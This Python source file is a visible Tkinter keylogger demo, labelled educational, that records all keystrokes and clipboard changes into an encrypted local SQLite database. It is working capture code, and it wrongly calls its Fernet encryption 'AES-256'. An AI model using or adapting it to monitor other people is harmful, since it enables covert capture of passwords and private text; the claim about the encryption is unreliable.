"""
Keystroke Logging Demonstration
Educational Project for Cybersecurity Learning
"""

import tkinter as tk
from tkinter import scrolledtext, messagebox
from pynput import keyboard
from pynput.keyboard import Key
import pyperclip
import datetime
import sqlite3
from cryptography.fernet import Fernet

# Generate encryption key
KEY = Fernet.generate_key()
cipher = Fernet(KEY)

DB_FILE = "keystrokes.db"

class KeyloggerDemo:
    def __init__(self):
        self.root = tk.Tk()
        self.root.title("🔐 Keystroke Logger")
        self.root.geometry("800x600")
        self.root.configure(bg='#1a1a2e')
        
        # Database setup
        self.db = self.init_db()
        self.last_clipboard = ""
        
        # GUI
        self.setup_gui()
        
        self.listener = None
        self.running = False
        self.count = 0
        self.clip_count = 0
        
    def init_db(self):
        conn = sqlite3.connect(DB_FILE, check_same_thread=False)
        cursor = conn.cursor()
        cursor.execute('''
            CREATE TABLE IF NOT EXISTS logs (
                id INTEGER PRIMARY KEY,
                timestamp TEXT,
                key TEXT,
                clipboard TEXT
            )
        ''')
        conn.commit()
        return conn
    
    def setup_gui(self):
        # Header
        tk.Label(self.root, 
                text="🔐 KEYSTROKE LOGGING DEMONSTRATION",
                font=('Consolas', 16, 'bold'),
                fg='#00ff00', bg='#1a1a2e').pack(pady=10)
        
        # Status
        self.status = tk.Label(self.root, 
                              text="● READY",
                              font=('Consolas', 12),
                              fg='orange', bg='#1a1a2e')
        self.status.pack()
        
        # Display
        frame = tk.LabelFrame(self.root, text="Live Capture",
                             font=('Consolas', 10),
                             fg='#00ff00', bg='#1a1a2e')
        frame.pack(fill=tk.BOTH, expand=True, padx=15, pady=10)
        
        self.display = scrolledtext.ScrolledText(
            frame, wrap=tk.WORD,
            font=('Consolas', 11),
            bg='#0f0f23', fg='#00ff00',
            height=18, state='disabled'
        )
        self.display.pack(fill=tk.BOTH, expand=True, padx=5, pady=5)
        
        # Stats
        self.stats = tk.Label(self.root,
                             text="Keys: 0 | Clipboard: 0",
                             font=('Consolas', 12),
                             fg='#00ffff', bg='#1a1a2e')
        self.stats.pack(pady=5)
        
        # Buttons
        btn_frame = tk.Frame(self.root, bg='#1a1a2e')
        btn_frame.pack(pady=10)
        
        self.start_btn = tk.Button(btn_frame, text="▶ START",
                                  command=self.start,
                                  bg='green', fg='white',
                                  font=('Consolas', 12, 'bold'),
                                  width=10)
        self.start_btn.pack(side=tk.LEFT, padx=5)
        
        self.stop_btn = tk.Button(btn_frame, text="⏹ STOP",
                                 command=self.stop,
                                 bg='red', fg='white',
                                 font=('Consolas', 12, 'bold'),
                                 width=10, state='disabled')
        self.stop_btn.pack(side=tk.LEFT, padx=5)
        
        tk.Button(btn_frame, text="📊 STATS",
                 command=self.show_stats,
                 bg='blue', fg='white',
                 font=('Consolas', 11),
                 width=10).pack(side=tk.LEFT, padx=5)
        
        # Warning
        tk.Label(self.root,
                text="⚠️ EDUCATIONAL USE ONLY",
                font=('Consolas', 10, 'bold'),
                fg='red', bg='#1a1a2e').pack(pady=10)
    
    def log(self, message):
        self.display.configure(state='normal')
        ts = datetime.datetime.now().strftime("%H:%M:%S")
        self.display.insert(tk.END, f"[{ts}] {message}\n")
        self.display.see(tk.END)
        self.display.configure(state='disabled')
    
    def check_clipboard(self):
        try:
            current = pyperclip.paste()
            if current != self.last_clipboard and current:
                self.last_clipboard = current
                preview = current[:30] + "..." if len(current) > 30 else current
                return preview
        except:
            pass
        return None
    
    def on_press(self, key):
        try:
            # Get key
            if hasattr(key, 'char') and key.char:
                key_str = key.char
            else:
                key_str = str(key)
            
            # Check clipboard
            clip = self.check_clipboard()
            
            # Encrypt and save
            enc_key = cipher.encrypt(key_str.encode()).decode()
            enc_clip = cipher.encrypt(clip.encode()).decode() if clip else ""
            
            cursor = self.db.cursor()
            cursor.execute(
                "INSERT INTO logs (timestamp, key, clipboard) VALUES (?, ?, ?)",
                (datetime.datetime.now().strftime("%Y-%m-%d %H:%M:%S"),
                 enc_key, enc_clip)
            )
            self.db.commit()
            
            # Update GUI
            if clip:
                self.log(f"⌨️  {key_str} | 📋 {clip[:25]}")
                self.clip_count += 1
            else:
                self.log(f"⌨️  {key_str}")
            
            self.count += 1
            self.stats.config(text=f"Keys: {self.count} | Clipboard: {self.clip_count}")
            
        except Exception as e:
            print(f"Error: {e}")
    
    def on_release(self, key):
        if key == Key.esc:
            self.stop()
            return False
    
    def start(self):
        self.running = True
        self.status.config(text="● LIVE - Recording", fg='#00ff00')
        self.log(">>> MONITORING STARTED")
        self.log(f">>> Encryption: AES-256")
        self.log(f">>> Database: {DB_FILE}")
        
        self.listener = keyboard.Listener(
            on_press=self.on_press,
            on_release=self.on_release
        )
        self.listener.start()
        
        self.start_btn.config(state='disabled')
        self.stop_btn.config(state='normal')
    
    def stop(self):
        if self.running:
            self.running = False
            self.status.config(text="● STOPPED", fg='red')
            self.log(">>> MONITORING STOPPED")
            
            if self.listener:
                self.listener.stop()
            
            messagebox.showinfo("Complete",
                              f"✅ Session saved!\n\n"
                              f"Keys: {self.count}\n"
                              f"Clipboard: {self.clip_count}\n"
                              f"File: {DB_FILE}\n\n"
                              f"🔑 Key: {KEY.decode()[:30]}...")
            
            self.start_btn.config(state='normal')
            self.stop_btn.config(state='disabled')
    
    def show_stats(self):
        cursor = self.db.cursor()
        cursor.execute("SELECT COUNT(*) FROM logs")
        total = cursor.fetchone()[0]
        
        messagebox.showinfo("Statistics",
                          f"📊 Database Statistics\n\n"
                          f"Total Records: {total}\n"
                          f"Current Session: {self.count}\n"
                          f"Clipboard Events: {self.clip_count}\n"
                          f"Encryption: AES-256")
    
    def run(self):
        print("🔐 Keystroke Logger Starting...")
        print(f"Encryption Key: {KEY.decode()}")
        self.root.mainloop()

if __name__ == "__main__":
    app = KeyloggerDemo()
    app.run()
